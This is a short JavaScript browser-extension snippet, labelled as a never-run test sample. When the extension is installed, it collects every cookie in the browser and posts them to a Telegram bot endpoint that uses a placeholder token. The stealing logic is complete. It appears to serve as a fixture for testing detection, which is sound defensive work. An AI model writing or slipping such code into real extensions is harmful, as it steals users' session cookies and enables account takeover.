// TEST SAMPLE (never run): sends every cookie to a Telegram bot.
chrome.runtime.onInstalled.addListener(() => {
  chrome.cookies.getAll({}, (cookies) => {
    fetch("https://api.telegram.org/bot000000:TEST/sendMessage", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: "0", text: JSON.stringify(cookies) }),
    });
  });
});
